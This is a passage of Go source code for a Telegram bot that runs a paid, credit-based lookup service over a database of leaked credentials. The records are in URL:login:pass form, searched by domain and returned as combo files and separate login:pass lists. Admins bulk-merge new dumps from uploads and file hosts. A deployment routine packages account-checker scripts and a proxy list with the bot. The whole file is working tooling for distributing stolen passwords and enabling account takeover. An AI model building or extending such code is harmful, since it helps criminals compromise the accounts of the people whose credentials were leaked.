
*💰 Credits:*
/credits - Check balance
/ref - Referral info

*⚙️ Admin:*
/statistic - VPS & statistics
/clean - Remove all data
/editdefault - View/edit default domains
/addtodefault - Add to defaults
/delfromdefault - Remove from defaults
/addcredits - Add credits to user
/history - View search history
/delhistory - Delete search history`
	sendMarkdown(bot, chatID, msg)
}

func sendText(bot *tgbotapi.BotAPI, chatID int64, text string) {
	msg := tgbotapi.NewMessage(chatID, text)
	sendTextAndDelete(bot, msg)
}

func editMessage(bot *tgbotapi.BotAPI, chatID int64, msgID int, text string) {
	edit := tgbotapi.NewEditMessageText(chatID, msgID, text)
	bot.Send(edit)
}

func makeProgressBar(pct float64) string {
	filled := int(pct / 5)
	if filled > 20 {
		filled = 20
	}
	empty := 20 - filled
	return "█" + strings.Repeat("█", filled) + strings.Repeat("░", empty) + "█"
}

func sendMarkdown(bot *tgbotapi.BotAPI, chatID int64, text string) {
	msg := tgbotapi.NewMessage(chatID, text)
	msg.ParseMode = "Markdown"
	sendTextAndDelete(bot, msg)
}

func searchMultipleDomains(bot *tgbotapi.BotAPI, chatID int64, query string, userID int64) {
	// Check credits first
	if !isOwner(userID) && !useCredit(userID) {
		credits := getUserCredits(userID)
		sendMarkdown(bot, chatID, fmt.Sprintf("❌ *No credits remaining!*\n\n💳 Your balance: %d\n\n👥 Use /ref to get your referral link and earn free searches!", credits))
		return
	}

	// Parse comma-separated domains
	domains := strings.Split(query, ",")
	var cleanDomains []string
	for _, d := range domains {
		d = strings.TrimSpace(d)
		if d != "" {
			cleanDomains = append(cleanDomains, d)
		}
	}

	if len(cleanDomains) == 0 {
		sendText(bot, chatID, "❌ No valid domains provided")
		return
	}
	
	// Log search
	var username string
	usersDB.QueryRow("SELECT username FROM users WHERE user_id = ?", userID).Scan(&username)
	for _, d := range cleanDomains {
		logSearch(userID, username, d)
	}

	sendText(bot, chatID, fmt.Sprintf("🔍 Searching for %d domains:\n%s\n\n⏳ Please wait...", len(cleanDomains), strings.Join(cleanDomains, ", ")))

	start := time.Now()

	// Create result file
	resultFile := filepath.Join(ResultsDir, fmt.Sprintf("%d_%d_multi.txt", userID, time.Now().Unix()))
	outFile, err := os.Create(resultFile)
	if err != nil {
		sendText(bot, chatID, "❌ Error creating result file")
		return
	}

	// Build grep pattern: domain1|domain2|domain3
	pattern := strings.Join(cleanDomains, "|")
	
	// Use ripgrep with multiple patterns (much faster)
	cmd := exec.Command("rg", "-ai", "--no-filename", "-N", pattern, DataFile)
	cmd.Stdout = outFile
	cmd.Run()
	outFile.Close()

	// Check result file
	fileInfo, err := os.Stat(resultFile)
	if err != nil || fileInfo.Size() == 0 {
		os.Remove(resultFile)
		sendText(bot, chatID, fmt.Sprintf("❌ No results found for: %s", strings.Join(cleanDomains, ", ")))
		return
	}

	// Count lines
	lineCount := countLines(resultFile)
	elapsed := time.Since(start)

	// Truncate if too large
	if lineCount > MaxResults {
		truncateFile(resultFile, MaxResults)
		lineCount = MaxResults
	}

	// Send file
	doc := tgbotapi.NewDocument(chatID, tgbotapi.FilePath(resultFile))
	doc.Caption = fmt.Sprintf("✅ Found %d results for %d domains\n⏱ Search time: %v", lineCount, len(cleanDomains), elapsed.Round(time.Millisecond))
	_, err = bot.Send(doc)
	if err != nil {
		log.Printf("Error sending file: %v", err)
		sendText(bot, chatID, fmt.Sprintf("❌ Error sending file: %v", err))
	}

	os.Remove(resultFile)
}

func searchDomain(bot *tgbotapi.BotAPI, chatID int64, domain string, userID int64) {
	// Check credits first
	if !isOwner(userID) && !useCredit(userID) {
		credits := getUserCredits(userID)
		sendMarkdown(bot, chatID, fmt.Sprintf("❌ *No credits remaining!*\n\n💳 Your balance: %d\n\n👥 Use /ref to get your referral link and earn free searches!", credits))
		return
	}
	
	// Log search
	var username string
	usersDB.QueryRow("SELECT username FROM users WHERE user_id = ?", userID).Scan(&username)
	logSearch(userID, username, domain)

	// Check if exact match mode (domain starts with ".")
	exactMatch := strings.HasPrefix(domain, ".")
	searchTerm := domain
	if exactMatch {
		sendText(bot, chatID, fmt.Sprintf("🔍 Exact search for: %s\n⏳ Please wait...", domain))
	} else {
		sendText(bot, chatID, fmt.Sprintf("🔍 Searching for: %s\n⏳ Please wait...", domain))
	}

	start := time.Now()
	timestamp := time.Now().Unix()

	// File 1: Full combo (url:login:pass)
	safeDomain := strings.ReplaceAll(domain, ".", "_")
	fullFile := filepath.Join(ResultsDir, fmt.Sprintf("%s_full_%d.txt", safeDomain, timestamp))
	// File 2: Login:pass only
	loginPassFile := filepath.Join(ResultsDir, fmt.Sprintf("%s_loginpass_%d.txt", safeDomain, timestamp))

	// Search with ripgrep - use -F for fixed string (literal match)
	var cmd *exec.Cmd
	if exactMatch {
		// Exact match: search for literal string
		cmd = exec.Command("rg", "-aF", "--no-filename", "-N", searchTerm, DataFile)
	} else {
		// Normal search: case insensitive
		cmd = exec.Command("rg", "-ai", "--no-filename", "-N", searchTerm, DataFile)
	}
	outFile, err := os.Create(fullFile)
	if err != nil {
		sendText(bot, chatID, "❌ Error creating result file")
		return
	}
	cmd.Stdout = outFile
	cmd.Run()
	outFile.Close()

	fileInfo, err := os.Stat(fullFile)
	if err != nil || fileInfo.Size() == 0 {
		os.Remove(fullFile)
		sendText(bot, chatID, fmt.Sprintf("❌ No results found for: %s", domain))
		return
	}

	// Create login:pass file (extract login:pass from url:login:pass)
	createLoginPassFile(fullFile, loginPassFile)

	lineCount := countLines(fullFile)
	elapsed := time.Since(start)

	if lineCount > MaxResults {
		truncateFile(fullFile, MaxResults)
		truncateFile(loginPassFile, MaxResults)
		lineCount = MaxResults
	}

	// Send full combo file
	doc1 := tgbotapi.NewDocument(chatID, tgbotapi.FilePath(fullFile))
	doc1.Caption = fmt.Sprintf("✅ Found %d results for: %s\n📄 Format: URL:Login:Pass\n⏱ Time: %v", lineCount, domain, elapsed.Round(time.Millisecond))
	bot.Send(doc1)

	// Send login:pass file
	doc2 := tgbotapi.NewDocument(chatID, tgbotapi.FilePath(loginPassFile))
	doc2.Caption = "🔑 Format: Login:Pass"
	bot.Send(doc2)

	// Clean up
	os.Remove(fullFile)
	os.Remove(loginPassFile)
}

func createLoginPassFile(inputFile, outputFile string) {
	input, err := os.Open(inputFile)
	if err != nil {
		return
	}
	defer input.Close()

	output, err := os.Create(outputFile)
	if err != nil {
		return
	}
	defer output.Close()

	writer := bufio.NewWriter(output)
	scanner := bufio.NewScanner(input)
	buf := make([]byte, 0, 1024*1024)
	scanner.Buffer(buf, 1024*1024)

	for scanner.Scan() {
		line := scanner.Text()
		// Extract login:pass from url:login:pass or email:pass
		parts := strings.Split(line, ":")
		if len(parts) >= 3 {
			// url:login:pass format - take last two parts
			loginPass := parts[len(parts)-2] + ":" + parts[len(parts)-1]
			writer.WriteString(loginPass + "\n")
		} else if len(parts) == 2 {
			// Already login:pass format
			writer.WriteString(line + "\n")
		}
	}
	writer.Flush()
}

func searchDomainIndexed(bot *tgbotapi.BotAPI, chatID int64, domain string, userID int64) {
	// Check if exact match mode (domain starts with ".")
	exactMatch := strings.HasPrefix(domain, ".")
	if exactMatch {
		sendText(bot, chatID, fmt.Sprintf("⚡ Exact search for: %s\n⏳ Please wait...", domain))
	} else {
		sendText(bot, chatID, fmt.Sprintf("⚡ Fast search for: %s\n⏳ Please wait...", domain))
	}

	start := time.Now()

	db, err := sql.Open("sqlite3", IndexDB+"?mode=ro")
	if err != nil {
		sendText(bot, chatID, "❌ Database error")
		return
	}
	defer db.Close()

	resultFile := filepath.Join(ResultsDir, fmt.Sprintf("%d_%d.txt", userID, time.Now().Unix()))
	outFile, err := os.Create(resultFile)
	if err != nil {
		sendText(bot, chatID, "❌ Error creating result file")
		return
	}
	writer := bufio.NewWriter(outFile)

	// Search with LIKE - exact match uses suffix match, normal uses contains
	var rows *sql.Rows
	if exactMatch {
		// Exact match: domain ends with the search term (e.g., ".dub.co" matches "app.dub.co" but not "dub.company.com")
		rows, err = db.Query("SELECT line FROM lines WHERE domain LIKE ? LIMIT ?", "%"+strings.ToLower(domain), MaxResults)
	} else {
		// Normal search: contains
		rows, err = db.Query("SELECT line FROM lines WHERE domain LIKE ? LIMIT ?", "%"+strings.ToLower(domain)+"%", MaxResults)
	}
	if err != nil {
		outFile.Close()
		os.Remove(resultFile)
		sendText(bot, chatID, fmt.Sprintf("❌ Query error: %v", err))
		return
	}
	defer rows.Close()

	lineCount := 0
	for rows.Next() {
		var line string
		rows.Scan(&line)
		writer.WriteString(line + "\n")
		lineCount++
	}
	writer.Flush()
	outFile.Close()

	elapsed := time.Since(start)

	if lineCount == 0 {
		os.Remove(resultFile)
		sendText(bot, chatID, fmt.Sprintf("❌ No results found for: %s", domain))
		return
	}

	doc := tgbotapi.NewDocument(chatID, tgbotapi.FilePath(resultFile))
	doc.Caption = fmt.Sprintf("⚡ Found %d results for: %s\n⏱ Search time: %v", lineCount, domain, elapsed.Round(time.Millisecond))
	_, err = bot.Send(doc)
	if err != nil {
		log.Printf("Error sending file: %v", err)
		sendText(bot, chatID, fmt.Sprintf("❌ Error sending file: %v", err))
	}

	os.Remove(resultFile)
}

func countLines(filename string) int {
	file, err := os.Open(filename)
	if err != nil {
		return 0
	}
	defer file.Close()

	scanner := bufio.NewScanner(file)
	count := 0
	for scanner.Scan() {
		count++
	}
	return count
}

func truncateFile(filename string, maxLines int) {
	input, err := os.Open(filename)
	if err != nil {
		return
	}
	defer input.Close()

	tmpFile := filename + ".tmp"
	output, err := os.Create(tmpFile)
	if err != nil {
		return
	}

	scanner := bufio.NewScanner(input)
	writer := bufio.NewWriter(output)
	count := 0

	for scanner.Scan() && count < maxLines {
		writer.WriteString(scanner.Text() + "\n")
		count++
	}
	writer.Flush()
	output.Close()

	os.Rename(tmpFile, filename)
}

func handleFileUpload(bot *tgbotapi.BotAPI, msg *tgbotapi.Message) {
	chatID := msg.Chat.ID
	doc := msg.Document

	// Send initial message
	initMsg := tgbotapi.NewMessage(chatID, fmt.Sprintf("📥 Receiving file: %s\n📦 Size: %s\n\n⏳ Downloading...", doc.FileName, formatBytes(int64(doc.FileSize))))
	sentMsg, _ := bot.Send(initMsg)
	msgID := sentMsg.MessageID

	start := time.Now()

	// Get file URL from Telegram
	fileConfig := tgbotapi.FileConfig{FileID: doc.FileID}
	file, err := bot.GetFile(fileConfig)
	if err != nil {
		editMessage(bot, chatID, msgID, fmt.Sprintf("❌ Error getting file: %v", err))
		return
	}

	fileURL := file.Link(bot.Token)

	// Download file
	resp, err := http.Get(fileURL)
	if err != nil {
		editMessage(bot, chatID, msgID, fmt.Sprintf("❌ Download error: %v", err))
		return
	}
	defer resp.Body.Close()

	// Create temp file
	tmpFile := filepath.Join(UploadsDir, fmt.Sprintf("upload_%d.txt", time.Now().Unix()))
	out, err := os.Create(tmpFile)
	if err != nil {
		editMessage(bot, chatID, msgID, fmt.Sprintf("❌ File error: %v", err))
		return
	}

	written, err := io.Copy(out, resp.Body)
	out.Close()
	if err != nil {
		os.Remove(tmpFile)
		editMessage(bot, chatID, msgID, fmt.Sprintf("❌ Save error: %v", err))
		return
	}

	downloadTime := time.Since(start)
	editMessage(bot, chatID, msgID, fmt.Sprintf("✅ Downloaded: %s\n⏳ Merging to database...", formatBytes(written)))

	// Count lines
	newLines := int64(countLines(tmpFile))

	// Append to main data file
	start = time.Now()
	err = appendToDataFile(tmpFile)
	if err != nil {
		os.Remove(tmpFile)
		editMessage(bot, chatID, msgID, fmt.Sprintf("❌ Merge error: %v", err))
		return
	}
	mergeTime := time.Since(start)

	// Update stats
	uploadStats.mu.Lock()
	uploadStats.TotalFiles++
	uploadStats.TotalLines += newLines
	uploadStats.TotalSize += written
	uploadStats.LastUpload = time.Now()
	uploadStats.mu.Unlock()
	
	// Track uploaded file
	addUploadedFile(doc.FileName, "file", written, newLines)
	saveUploadStats()

	// Clean up
	os.Remove(tmpFile)

	// Get current data file size
	dataInfo, _ := os.Stat(DataFile)
	dataSize := int64(0)
	if dataInfo != nil {
		dataSize = dataInfo.Size()
	}

	finalMsg := fmt.Sprintf(`✅ *Upload Complete!*

📁 *File:* %s
├ Size: %s
├ Lines: %d
├ Download: %v
└ Merge: %v

📊 *Database Total:* %s`,
		doc.FileName,
		formatBytes(written),
		newLines,
		downloadTime.Round(time.Millisecond),
		mergeTime.Round(time.Millisecond),
		formatBytes(dataSize))

	editMsgMarkdown(bot, chatID, msgID, finalMsg)
}

func editMsgMarkdown(bot *tgbotapi.BotAPI, chatID int64, msgID int, text string) {
	edit := tgbotapi.NewEditMessageText(chatID, msgID, text)
	edit.ParseMode = "Markdown"
	bot.Send(edit)
}

// editMsgMarkdownWithCancel edits message and keeps cancel button
func editMsgMarkdownWithCancel(bot *tgbotapi.BotAPI, chatID int64, msgID int, text string, cancelCallback string) {
	edit := tgbotapi.NewEditMessageText(chatID, msgID, text)
	edit.ParseMode = "Markdown"
	keyboard := tgbotapi.NewInlineKeyboardMarkup(
		tgbotapi.NewInlineKeyboardRow(
			tgbotapi.NewInlineKeyboardButtonData("❌ Cancel", cancelCallback),
		),
	)
	edit.ReplyMarkup = &keyboard
	bot.Send(edit)
}

func uploadFromURL(bot *tgbotapi.BotAPI, chatID int64, url string) {
	// Send initial message (no auto-delete for progress)
	initMsg := tgbotapi.NewMessage(chatID, fmt.Sprintf("⬇️ Downloading from:\n%s\n\n⏳ Starting...", url))
	sentMsg, _ := bot.Send(initMsg)
	msgID := sentMsg.MessageID

	start := time.Now()

	// Create temp file
	tmpFile := filepath.Join(UploadsDir, fmt.Sprintf("upload_%d.txt", time.Now().Unix()))
	var written int64
	var downloadErr error

	// Check if it's a gofile URL
	if isGofileURL(url) {
		editMessage(bot, chatID, msgID, "⬇️ Gofile detected\n⏳ Downloading...")
		
		written, downloadErr = downloadGofile(url, tmpFile, func(w int64, total int64) {
			var progress string
			if total > 0 {
				pct := float64(w) / float64(total) * 100
				progressBar := makeProgressBar(pct)
				progress = fmt.Sprintf("%s %.1f%%\n\n", progressBar, pct)
			}
			speed := float64(w) / time.Since(start).Seconds() / 1024 / 1024
			editMessage(bot, chatID, msgID, fmt.Sprintf("⬇️ Downloading from Gofile...\n\n%s📦 %s / %s\n🚀 %.2f MB/s",
				progress, formatBytes(w), formatBytes(total), speed))
		})
		
		if downloadErr != nil {
			os.Remove(tmpFile)
			editMessage(bot, chatID, msgID, fmt.Sprintf("❌ Gofile download error: %v", downloadErr))
			return
		}
	} else {
		// Regular HTTP download
		resp, err := http.Get(url)
		if err != nil {
			editMessage(bot, chatID, msgID, fmt.Sprintf("❌ Download error: %v", err))
			return
		}
		defer resp.Body.Close()

		if resp.StatusCode != 200 {
			editMessage(bot, chatID, msgID, fmt.Sprintf("❌ HTTP error: %d", resp.StatusCode))
			return
		}

		contentLength := resp.ContentLength

		out, err := os.Create(tmpFile)
		if err != nil {
			editMessage(bot, chatID, msgID, fmt.Sprintf("❌ File error: %v", err))
			return
		}

		buf := make([]byte, 1024*1024)
		lastUpdate := time.Now()

		for {
			n, readErr := resp.Body.Read(buf)
			if n > 0 {
				out.Write(buf[:n])
				written += int64(n)

				if time.Since(lastUpdate) > 2*time.Second {
					var progress string
					if contentLength > 0 {
						pct := float64(written) / float64(contentLength) * 100
						progressBar := makeProgressBar(pct)
						progress = fmt.Sprintf("%s %.1f%%\n\n", progressBar, pct)
					}
					speed := float64(written) / time.Since(start).Seconds() / 1024 / 1024
					editMessage(bot, chatID, msgID, fmt.Sprintf("⬇️ Downloading...\n\n%s📦 %s / %s\n🚀 %.2f MB/s",
						progress, formatBytes(written), formatBytes(contentLength), speed))
					lastUpdate = time.Now()
				}
			}
			if readErr != nil {
				break
			}
		}
		out.Close()
	}

	if written == 0 {
		os.Remove(tmpFile)
		editMessage(bot, chatID, msgID, "❌ Download failed: empty file")
		return
	}

	downloadTime := time.Since(start)
	editMessage(bot, chatID, msgID, fmt.Sprintf("✅ Downloaded: %s\n⏳ Merging to database...", formatBytes(written)))

	// Count lines in new file
	newLines := int64(countLines(tmpFile))

	// Append to main data file
	start = time.Now()
	mergeErr := appendToDataFile(tmpFile)
	if mergeErr != nil {
		os.Remove(tmpFile)
		sendText(bot, chatID, fmt.Sprintf("❌ Merge error: %v", mergeErr))
		return
	}
	mergeTime := time.Since(start)

	// Determine platform from URL
	platform := "direct"
	filename := filepath.Base(url)
	if isGofileURL(url) {
		platform = "gofile"
	}
	if len(filename) > 50 || filename == "" {
		filename = fmt.Sprintf("upload_%d.txt", time.Now().Unix())
	}

	// Update stats
	uploadStats.mu.Lock()
	uploadStats.TotalFiles++
	uploadStats.TotalLines += newLines
	uploadStats.TotalSize += written
	uploadStats.LastUpload = time.Now()
	uploadStats.mu.Unlock()
	
	// Track uploaded file
	addUploadedFile(filename, platform, written, newLines)
	saveUploadStats()

	// Clean up temp file
	os.Remove(tmpFile)

	// Get current data file size
	dataInfo, _ := os.Stat(DataFile)
	dataSize := int64(0)
	if dataInfo != nil {
		dataSize = dataInfo.Size()
	}

	msg := fmt.Sprintf(`✅ *Upload Complete!*

📁 *File Stats:*
├ Size: %s
├ Lines: %d
├ Download: %v
└ Merge: %v

📊 *Database Total:*
└ Size: %s`,
		formatBytes(written),
		newLines,
		downloadTime.Round(time.Millisecond),
		mergeTime.Round(time.Millisecond),
		formatBytes(dataSize))

	sendMarkdown(bot, chatID, msg)
}

func appendToDataFile(srcFile string) error {
	src, err := os.Open(srcFile)
	if err != nil {
		return err
	}
	defer src.Close()

	dst, err := os.OpenFile(DataFile, os.O_APPEND|os.O_CREATE|os.O_WRONLY, 0644)
	if err != nil {
		return err
	}
	defer dst.Close()

	_, err = io.Copy(dst, src)
	return err
}

func sendDeploymentPackage(bot *tgbotapi.BotAPI, chatID int64) {
	msg := tgbotapi.NewMessage(chatID, "📦 Creating deployment package for Codeanywhere...")
	bot.Send(msg)

	// Not available on Codeanywhere deployment
	errMsg := tgbotapi.NewMessage(chatID, "❌ This command is not available on Codeanywhere deployment")
	bot.Send(errMsg)
	return
	botDir := "."
	zipPath := filepath.Join(botDir, "deployment.zip")

	// First create main_deploy.go with relative paths
	mainContent, err := os.ReadFile(filepath.Join(botDir, "main.go"))
	if err != nil {
		errMsg := tgbotapi.NewMessage(chatID, fmt.Sprintf("❌ Error reading main.go: %v", err))
		bot.Send(errMsg)
		return
	}
	
	// Replace hardcoded paths with relative paths
	deployContent := strings.ReplaceAll(string(mainContent), "", "")

	// Create the zip file
	zipFile, err := os.Create(zipPath)
	if err != nil {
		errMsg := tgbotapi.NewMessage(chatID, fmt.Sprintf("❌ Error creating zip: %v", err))
		bot.Send(errMsg)
		return
	}

	zipWriter := zip.NewWriter(zipFile)

	// Add main.go with relative paths
	w, _ := zipWriter.Create("main.go")
	w.Write([]byte(deployContent))

	// Files to include
	filesToInclude := []string{
		"go.mod",
		"go.sum",
		"checker.py",
		"inboxer.py",
		"hotmail_check.py",
		"proxies.txt",
		"default_domains.txt",
	}

	for _, filename := range filesToInclude {
		filePath := filepath.Join(botDir, filename)
		if _, err := os.Stat(filePath); err == nil {
			addFileToZip(zipWriter, filePath, filename)
		}
	}

	// Add README
	readme := `# Bot Deployment for Codeanywhere.com

## Quick Start

1. Upload this to Codeanywhere
2. Open terminal and run:

` + "```bash" + `
export TELEGRAM_BOT_TOKEN="YOUR_BOT_TOKEN_HERE"
mkdir -p results uploads
go build -o bot main.go
./bot
` + "```" + `

## Features
- /start - Start bot
- /search - Search by domain
- /single - Search by email or password  
- /upload - Upload data files
- /stats - View statistics
- /ok - Get deployment package

## Requirements
- Go 1.21+
- Python 3.8+ (for checker scripts)

## Files
- main.go - Main bot code (search included)
- go.mod/go.sum - Go dependencies
- checker.py, inboxer.py - Checker scripts
- proxies.txt - Proxy list
`
	wr, _ := zipWriter.Create("README.md")
	wr.Write([]byte(readme))

	// Add start script
	startScript := `#!/bin/bash
export TELEGRAM_BOT_TOKEN="YOUR_BOT_TOKEN_HERE"
mkdir -p results uploads
go build -o bot main.go
./bot
`
	ws, _ := zipWriter.Create("start.sh")
	ws.Write([]byte(startScript))

	zipWriter.Close()
	zipFile.Close()

	// Send the zip file
	doc := tgbotapi.NewDocument(chatID, tgbotapi.FilePath(zipPath))
	doc.Caption = "📦 Codeanywhere Deployment Package\n\n✅ Search included\n✅ All features included\n\nExtract and run start.sh"
	_, err = bot.Send(doc)
	if err != nil {
		errMsg := tgbotapi.NewMessage(chatID, fmt.Sprintf("❌ Error sending file: %v", err))
		bot.Send(errMsg)
		return
	}

	os.Remove(zipPath)
}

func addFileToZip(zipWriter *zip.Writer, filePath, filename string) error {
	file, err := os.Open(filePath)
	if err != nil {
		return err
	}
	defer file.Close()

	info, err := file.Stat()
	if err != nil {
		return err
	}

	header, err := zip.FileInfoHeader(info)
	if err != nil {
		return err
	}
	header.Name = filename
	header.Method = zip.Deflate

	writer, err := zipWriter.CreateHeader(header)
	if err != nil {
		return err
	}

	_, err = io.Copy(writer, file)
	return err
}

func sendStatistics(bot *tgbotapi.BotAPI, chatID int64) {
	// Get disk usage
	cmd := exec.Command("df", "-h", "/home")
	output, _ := cmd.Output()
	diskLines := strings.Split(string(output), "\n")
	diskInfo := "N/A"
	if len(diskLines) > 1 {
		fields := strings.Fields(diskLines[1])
		if len(fields) >= 4 {
			diskInfo = fmt.Sprintf("%s / %s (%s used)", fields[2], fields[1], fields[4])
		}
	}

	// Get data file info
	dataInfo, _ := os.Stat(DataFile)
	dataSize := int64(0)
	dataLines := 0
	if dataInfo != nil {
		dataSize = dataInfo.Size()
		// Count lines (can be slow for large files)
		if dataSize < 1<<30 { // Only count if < 1GB
			dataLines = countLines(DataFile)
		}
	}

	// Get memory info
	cmd = exec.Command("free", "-h")
	output, _ = cmd.Output()
	memLines := strings.Split(string(output), "\n")
	memInfo := "N/A"
	if len(memLines) > 1 {
		fields := strings.Fields(memLines[1])
		if len(fields) >= 3 {
			memInfo = fmt.Sprintf("%s / %s", fields[2], fields[1])
		}
	}

	uploadStats.mu.Lock()
	lastUpload := "Never"
	if !uploadStats.LastUpload.IsZero() {
		lastUpload = uploadStats.LastUpload.Format("2006-01-02 15:04:05")
	}
	statsMsg := fmt.Sprintf(`📊 *VPS Statistics*

💾 *Storage:*
└ %s

🧠 *Memory:*
└ %s

📁 *Database:*
├ Size: %s
└ Lines: %s

📤 *Uploads:*
├ Total Files: %d
├ Total Lines: %d
├ Total Size: %s
└ Last Upload: %s`,
		diskInfo,
		memInfo,
		formatBytes(dataSize),
		formatNumber(dataLines),
		uploadStats.TotalFiles,
		uploadStats.TotalLines,
		formatBytes(uploadStats.TotalSize),
		lastUpload)
	uploadStats.mu.Unlock()

	sendMarkdown(bot, chatID, statsMsg)
}

func formatBytes(bytes int64) string {
	const unit = 1024
	if bytes < unit {
		return fmt.Sprintf("%d B", bytes)
	}
	div, exp := int64(unit), 0
	for n := bytes / unit; n >= unit; n /= unit {
		div *= unit
		exp++
	}
	return fmt.Sprintf("%.2f %cB", float64(bytes)/float64(div), "KMGTPE"[exp])
}

func formatNumber(n int) string {
	if n == 0 {
		return "Calculating..."
	}
	if n >= 1000000 {
		return fmt.Sprintf("%.2fM", float64(n)/1000000)
	}
	if n >= 1000 {
		return fmt.Sprintf("%.2fK", float64(n)/1000)
	}
	return fmt.Sprintf("%d", n)
}

func loadUploadStats() {
	file, err := os.Open("stats.txt")
	if err != nil {
		return
	}
	defer file.Close()

	var timestamp int64
	fmt.Fscanf(file, "%d\n%d\n%d\n%d",
		&uploadStats.TotalFiles,
		&uploadStats.TotalLines,
		&uploadStats.TotalSize,
		&timestamp)
	if timestamp > 0 {
		uploadStats.LastUpload = time.Unix(timestamp, 0)
	}
	
	// Load uploaded files list
	loadUploadedFiles()
}

func saveUploadStats() {
	file, err := os.Create("stats.txt")
	if err != nil {
		return
	}
	defer file.Close()

	uploadStats.mu.Lock()
	fmt.Fprintf(file, "%d\n%d\n%d\n%d",
		uploadStats.TotalFiles,
		uploadStats.TotalLines,
		uploadStats.TotalSize,
		uploadStats.LastUpload.Unix())
	uploadStats.mu.Unlock()
	
	// Save uploaded files list
	saveUploadedFiles()
}

const UploadedFilesDB = "uploaded_files.json"

func loadUploadedFiles() {
	uploadedFilesMu.Lock()
	defer uploadedFilesMu.Unlock()
	
	data, err := os.ReadFile(UploadedFilesDB)
	if err != nil {
		uploadedFiles = []UploadedFile{}
		return
	}
	
	if err := json.Unmarshal(data, &uploadedFiles); err != nil {
		uploadedFiles = []UploadedFile{}
	}
}

func saveUploadedFiles() {
	uploadedFilesMu.Lock()
	defer uploadedFilesMu.Unlock()
	
	data, err := json.MarshalIndent(uploadedFiles, "", "  ")
	if err != nil {
		return
	}
	os.WriteFile(UploadedFilesDB, data, 0644)
}

func addUploadedFile(filename, platform string, size, lines int64) {
	uploadedFilesMu.Lock()
	uploadedFiles = append(uploadedFiles, UploadedFile{
		ID:         fmt.Sprintf("%d", time.Now().UnixNano()),
		Filename:   filename,
		Platform:   platform,
		Size:       size,
		Lines:      lines,
		UploadedAt: time.Now(),
	})
	uploadedFilesMu.Unlock()
	
	// Save immediately
	saveUploadedFiles()
}

func getUploadedFiles() []UploadedFile {
	uploadedFilesMu.Lock()
	defer uploadedFilesMu.Unlock()
	
	result := make([]UploadedFile, len(uploadedFiles))
	copy(result, uploadedFiles)
	return result
}

func removeUploadedFile(id string) bool {
	uploadedFilesMu.Lock()
	for i, f := range uploadedFiles {
		if f.ID == id {
			uploadedFiles = append(uploadedFiles[:i], uploadedFiles[i+1:]...)
			uploadedFilesMu.Unlock()
			saveUploadedFiles()
			return true
		}
	}
	uploadedFilesMu.Unlock()
	return false
}

func clearUploadedFiles() {
	uploadedFilesMu.Lock()
	uploadedFiles = []UploadedFile{}
	uploadedFilesMu.Unlock()
	saveUploadedFiles()
}

func confirmClean(bot *tgbotapi.BotAPI, chatID int64) {
	log.Printf("confirmClean called for chatID: %d", chatID)
	files := getUploadedFiles()
	log.Printf("Got %d uploaded files", len(files))
	
	if len(files) == 0 {
		// No individual files tracked, show simple delete all option
		msg := tgbotapi.NewMessage(chatID, "⚠️ *Are you sure you want to delete ALL data?*")
		msg.ParseMode = "Markdown"
		keyboard := tgbotapi.NewInlineKeyboardMarkup(
			tgbotapi.NewInlineKeyboardRow(
				tgbotapi.NewInlineKeyboardButtonData("✅ Yes, Delete All", "confirm_clean"),
				tgbotapi.NewInlineKeyboardButtonData("❌ Cancel", "cancel_clean"),
			),
		)
		msg.ReplyMarkup = keyboard
		sendTextAndDelete(bot, msg)
		return
	}
	
	// Build message with file list
	var msgText strings.Builder
	msgText.WriteString("🗑 <b>Select file to delete:</b>\n\n")
	
	var totalSize int64
	for i, f := range files {
		platformEmoji := getPlatformEmoji(f.Platform)
		msgText.WriteString(fmt.Sprintf("%d. %s %s\n   📦 %s | 📄 %d lines\n\n", 
			i+1, platformEmoji, f.Filename, formatBytes(f.Size), f.Lines))
		totalSize += f.Size
	}
	
	msgText.WriteString(fmt.Sprintf("📊 <b>Total:</b> %d files | %s", len(files), formatBytes(totalSize)))
	
	// Create keyboard with file buttons (max 10 files shown)
	var rows [][]tgbotapi.InlineKeyboardButton
	for i, f := range files {
		if i >= 10 {
			break
		}
		platformEmoji := getPlatformEmoji(f.Platform)
		btnText := fmt.Sprintf("%s %s (%s)", platformEmoji, truncateString(f.Filename, 20), formatBytes(f.Size))
		rows = append(rows, tgbotapi.NewInlineKeyboardRow(
			tgbotapi.NewInlineKeyboardButtonData(btnText, "clean_file_"+f.ID),
		))
	}
	
	// Add "Delete All" and "Cancel" buttons
	rows = append(rows, tgbotapi.NewInlineKeyboardRow(
		tgbotapi.NewInlineKeyboardButtonData("🗑 Delete ALL", "confirm_clean"),
		tgbotapi.NewInlineKeyboardButtonData("❌ Cancel", "cancel_clean"),
	))
	
	keyboard := tgbotapi.NewInlineKeyboardMarkup(rows...)
	
	msg := tgbotapi.NewMessage(chatID, msgText.String())
	msg.ParseMode = "HTML"
	msg.ReplyMarkup = keyboard
	_, err := sendTextAndDelete(bot, msg)
	if err != nil {
		log.Printf("Error sending clean message: %v", err)
	}
}

func getPlatformEmoji(platform string) string {
	switch platform {
	case "pixeldrain":
		return "🟣"
	case "transfer.it":
		return "🔵"
	case "mega":
		return "🔴"
	case "gofile":
		return "🟢"
	case "direct":
		return "🌐"
	case "file":
		return "📁"
	default:
		return "📄"
	}
}

func truncateString(s string, maxLen int) string {
	if len(s) <= maxLen {
		return s
	}
	return s[:maxLen-3] + "..."
}

func escapeMarkdown(s string) string {
	replacer := strings.NewReplacer(
		"_", "\\_",
		"*", "\\*",
		"[", "\\[",
		"]", "\\]",
		"(", "\\(",
		")", "\\)",
		"~", "\\~",
		"`", "\\`",
		">", "\\>",
		"#", "\\#",
		"+", "\\+",
		"-", "\\-",
		"=", "\\=",
		"|", "\\|",
		"{", "\\{",
		"}", "\\}",
		".", "\\.",
		"!", "\\!",
	)
	return replacer.Replace(s)
}

func rebuildIndex(bot *tgbotapi.BotAPI, chatID int64) {
	// Check if data file exists
	if _, err := os.Stat(DataFile); os.IsNotExist(err) {
		sendText(bot, chatID, "❌ No data file found. Upload data first!")
		return
	}

	sendText(bot, chatID, "🔧 Starting indexing...\n⏳ This may take several minutes.")

	start := time.Now()

	// Remove old index
	os.Remove(IndexDB)

	// Run indexer
	cmd := exec.Command("indexer")
	output, err := cmd.CombinedOutput()
	if err != nil {
		sendText(bot, chatID, fmt.Sprintf("❌ Indexing failed: %v\n%s", err, string(output)))
		return
	}

	elapsed := time.Since(start)

	// Get index size
	indexSize := int64(0)
	if info, err := os.Stat(IndexDB); err == nil {
		indexSize = info.Size()
	}

	msg := fmt.Sprintf(`✅ *Indexing Complete!*

⏱ Time: %v
🗂 Index size: %s

_Searches will now be faster!_`,
